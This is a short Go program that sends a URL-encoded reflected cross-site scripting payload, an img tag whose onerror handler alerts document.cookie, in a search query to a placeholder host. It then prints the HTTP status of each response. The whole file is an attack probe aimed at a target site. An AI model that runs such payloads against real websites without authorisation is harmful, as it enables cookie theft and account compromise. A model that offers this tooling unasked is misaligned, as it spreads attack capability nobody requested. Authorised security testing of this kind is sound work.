package main

import (
	"fmt"
	"net/http"
)

var xssPayloads = []string{"/search?q=%22%3E%3Cimg%20src=x%20onerror=alert(document.cookie)%3E"}

func main() {
	for _, p := range xssPayloads {
		resp, err := http.Get("http://target.example.com" + p)
		if err != nil {
			continue
		}
		fmt.Println(resp.Status)
	}
}
